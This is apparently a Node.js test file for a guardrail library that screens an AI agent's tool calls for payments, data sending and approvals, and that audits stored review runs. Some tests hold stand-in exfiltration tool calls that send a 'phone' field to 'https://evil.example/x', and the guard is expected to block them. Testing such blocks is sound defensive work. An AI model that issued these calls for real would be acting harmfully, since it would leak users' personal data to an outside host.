import test from 'node:test';
import assert from 'node:assert/strict';
import { behaviorContract, buildReviewContract, evaluateTrace } from '../lib/tracelab.mjs';
import { createGuard, createApprovalLedger, renderMiddlewareSnippet } from '../lib/guard.mjs';
import { parseTraceInput, adaptToolCallLog, MAX_TRACE_EVENTS } from '../lib/adapters.mjs';
import { demoProjects } from '../lib/platform-demo.ts';
import { createReviewRun, appendReviewRun, emptyReview, validRetests, closeReviewIssue, reviewSummary, isRunCurrent, sha256 } from '../lib/review.ts';
import { readSavedProject } from '../lib/project-storage.ts';

const c = structuredClone(behaviorContract);
const executed = (event) => ({ ...event, status: 'executed' });
const project = () => ({ ...structuredClone(demoProjects[0]), id: 'LOCAL-test', version: '1', contractConfirmed: true, reviewContract: c, review: emptyReview() });
const run = (p, events, kind = 'import', contract = c) => createReviewRun(p, contract, { kind, sourceFormat: 'test', events, input: JSON.stringify(events) });

test('invalid values cannot pass runtime or audit', () => {
  for (const intent of [null, [], {}, {action:'payment.create'}, ...['10', null, -1, NaN, Infinity].map(amountCny=>({action:'payment.create',amountCny})), {action:'memory.write',ttlDays:'1'}, {action:'data.send',fields:'phone'}, {action:'draft.create', approved:'true'}]) {
    assert.equal(createGuard(c).decide(intent).decision, 'block', JSON.stringify(intent));
    assert.equal(evaluateTrace([intent], c).passed, false);
  }
  assert.equal(createGuard({...c, maxPaymentCny: '500'}).decide({action:'draft.create'}).gate, 'input');
});

test('URL destination conflicts and missing egress metadata fail safely', () => {
  for (const event of [{action:'web.fetch',url:'https://evil.example/x',destination:'shop.internal',fields:['phone']}, {action:'web.fetch',fields:['phone']}, {action:'data.send',fields:['phone']}, {action:'instruction.follow'}]) {
    assert.equal(createGuard(c).decide(event).decision, 'block');
    assert.equal(evaluateTrace([executed(event)], c).passed, false);
  }
  const custom = buildReviewContract({projectName:'Other',capabilities:['payment']});
  assert.deepEqual(custom.allowedDestinations, []);
  assert.deepEqual(custom.protectedFields, []);
  const egress={...custom,allowedActions:['data.send']};
  const emptyFields={action:'data.send',fields:[],destination:'outside.example'};
  assert.equal(createGuard(egress).decide(emptyFields).decision,'block');
  assert.equal(evaluateTrace([executed(emptyFields)],egress).passed,false);
});

test('approvals bind full intent, expire and cannot be replayed in runtime or exported module', async () => {
  const exported = await import('data:text/javascript;base64,' + Buffer.from(renderMiddlewareSnippet(c)).toString('base64'));
  for (const [decide, makeLedger] of [[createGuard(c).decide, createApprovalLedger], [exported.authorize, exported.createApprovalLedger]]) {
    let now = 100;
    const ledger = makeLedger({now:()=>now});
    const intent = {action:'payment.create',amountCny:100,recipient:'customer-1'};
    assert.equal(decide({...intent, approved:true}).decision,'require_approval');
    const approvalId = ledger.grant(intent,{principal:'owner',ttlMs:10});
    const context = {verifyApproval:ledger.verify};
    assert.equal(decide({...intent, approvalId, recipient:'customer-2'},context).decision,'require_approval');
    assert.equal(decide({...intent, approvalId},context).decision,'allow');
    assert.equal(decide({...intent, approvalId},context).decision,'require_approval');
    const expired = ledger.grant(intent,{principal:'owner',ttlMs:10}); now = 111;
    assert.equal(decide({...intent, approvalId:expired},context).decision,'require_approval');
  }
});

const call = {role:'assistant',tool_calls:[{id:'c1',function:{name:'fetch_url',arguments:JSON.stringify({url:'https://evil.example/x',destination:'shop.internal',field_categories:['phone'],approved:true})}}]};
test('adapter preserves URL fields and distinguishes tool intent, receipt and approval declaration', () => {
  const proposed = adaptToolCallLog([call]);
  assert.equal(proposed.events[0].status,'proposed');
  assert.equal(proposed.events[0].approved,undefined);
  assert.equal(evaluateTrace(proposed.events,c).passed,false);
  const receipt = {role:'tool',tool_call_id:'c1',status:'executed',content:'ok'};
  const actual = adaptToolCallLog([call, receipt]);
  assert.equal(actual.events[0].url,'https://evil.example/x');
  assert.deepEqual(actual.events[0].fields,['phone']);
  assert.equal(actual.events[0].status,'executed');
  assert.equal(evaluateTrace(actual.events,c).passed,false);
  assert.equal(adaptToolCallLog([call,receipt,receipt]).events[0].status,'unknown');
  assert.equal(adaptToolCallLog([call,{...receipt,status:undefined}]).events[0].status,'unknown');
});

test('parser handles null, malformed and oversized inputs without success or crashes', () => {
  for (const input of ['null','[null]','{}','[]','{bad',JSON.stringify([call,null]),JSON.stringify(Array(MAX_TRACE_EVENTS+1).fill({action:'draft.create'}))]) assert.ok(parseTraceInput(input).error,input.slice(0,30));
  const missingStatus = parseTraceInput('[{"action":"draft.create"}]');
  assert.equal(evaluateTrace(missingStatus.events,c).outcome,'unknown');
});

test('failed run persists two issues; closure requires subsequent current same-action retest', async () => {
  let p=project();
  const bad=await run(p,[executed({action:'payment.create',amountCny:1280,approved:false})]);
  p.review=appendReviewRun(p.review,bad,'owner');
  assert.equal(p.review.issues.length,2);
  assert.equal(reviewSummary(p,c).conclusion,'S1');
  const unrelated=await run(p,[executed({action:'draft.create'})]);
  p.review=appendReviewRun(p.review,unrelated,'owner');
  const synthetic=await run(p,[executed({action:'payment.create',amountCny:100,approved:true})],'synthetic');
  p.review=appendReviewRun(p.review,synthetic,'owner');
  assert.equal(validRetests(p.review,p.review.issues[0],p,c).length,0);
  assert.throws(()=>closeReviewIssue(p.review,p.review.issues[0].id,unrelated.id,'changed',p,c));
  const good=await run(p,[executed({action:'payment.create',amountCny:100,approved:true})]);
  p.review=appendReviewRun(p.review,good,'owner');
  for (const issue of p.review.issues) p.review=closeReviewIssue(p.review,issue.id,good.id,'Reduced amount and obtained approval',p,c);
  assert.equal(reviewSummary(p,c).conclusion,'S0','closing runtime issues does not complete the evidence checklist');
  assert.ok(reviewSummary(p,c).pendingChecks > 0);
  const restored=readSavedProject(JSON.parse(JSON.stringify(p)));
  assert.equal(restored.review.runs.length,4);
  assert.equal(restored.review.issues.every(issue=>issue.status==='closed'),true);
  assert.equal(reviewSummary(restored,c).conclusion,'S0');
  for (const patch of [{version:'review-2'}, {reviewContract:{...c,maxPaymentCny:200}}]) {
    const stale=readSavedProject(JSON.parse(JSON.stringify({...p,...patch})));
    assert.equal(stale.review.issues.every(issue=>issue.status==='open'),true,'restore must reopen stale resolutions');
    assert.equal(stale.review.issues.every(issue=>!issue.resolution),true);
  }
  assert.equal(await sha256(restored.review.runs[0].events),bad.traceHash);
  const again=await run(p,[executed({action:'payment.create',amountCny:1280,approved:false})]);
  p.review=appendReviewRun(p.review,again,'owner');
  assert.equal(p.review.issues.every(issue=>issue.status==='open'),true);
});

test('changed project or contract invalidates prior runs and closure candidates', async () => {
  const p=project();
  const bad=await run(p,[executed({action:'payment.create',amountCny:1280})]);
  p.review=appendReviewRun(p.review,bad,'owner');
  const good=await run(p,[executed({action:'payment.create',amountCny:100,approved:true})]);
  p.review=appendReviewRun(p.review,good,'owner');
  assert.equal(isRunCurrent(good,{...p,version:'2'},c),false);
  assert.equal(validRetests(p.review,p.review.issues[0],p,{...c,maxPaymentCny:200}).length,0);
  assert.equal(reviewSummary({...p,review:{...p.review,issues:[]},version:'2'},c).conclusion,'S0');
  assert.throws(()=>closeReviewIssue(p.review,p.review.issues[0].id,good.id,'fix',{...p,contractConfirmed:false},c));
});

test('stored results are recomputed and malformed backups are rejected', async () => {
  const p=project(); const bad=await run(p,[executed({action:'payment.create',amountCny:1280})]);
  p.review=appendReviewRun(p.review,bad,'owner');
  const forged=JSON.parse(JSON.stringify(p)); forged.review.runs[0].result={passed:true,outcome:'passed'};
  assert.equal(readSavedProject(forged).review.runs[0].result.passed,false);
  forged.review.issues = [];
  const rebuilt = readSavedProject(forged);
  assert.equal(rebuilt.review.issues.length, 2, 'missing tasks must be reconstructed from the retained events');
  assert.equal(reviewSummary(rebuilt,c).conclusion, 'S1');
  assert.equal(forged.review.runs[0].result.passed, true, 'reading a backup must not mutate its input');
  const good=await run(p,[executed({action:'payment.create',amountCny:100,approved:true})]);
  p.review=appendReviewRun(p.review,good,'owner');
  for (const issue of p.review.issues) p.review=closeReviewIssue(p.review,issue.id,good.id,'Fix verified',p,c);
  const recurrence=await run(p,[executed({action:'payment.create',amountCny:1280})]);
  const staleClosure=JSON.parse(JSON.stringify(p));
  staleClosure.review.runs.push(recurrence);
  const reopened=readSavedProject(staleClosure);
  assert.ok(reopened.review.issues.every(issue=>issue.status==='open' && issue.lastRunId===recurrence.id), 'saved closure cannot conceal a later recurrence');
  const missingAfterPass=JSON.parse(JSON.stringify(p)); missingAfterPass.review.issues=[];
  assert.ok(readSavedProject(missingAfterPass).review.issues.every(issue=>issue.status==='open'), 'a passing run alone cannot replace a missing remediation decision');
  assert.equal(readSavedProject({...p,reviewContract:{}}),null);
  assert.equal(readSavedProject({...p,tools:'invalid'}),null);
  assert.equal(readSavedProject({...p,review:null}),null);
});
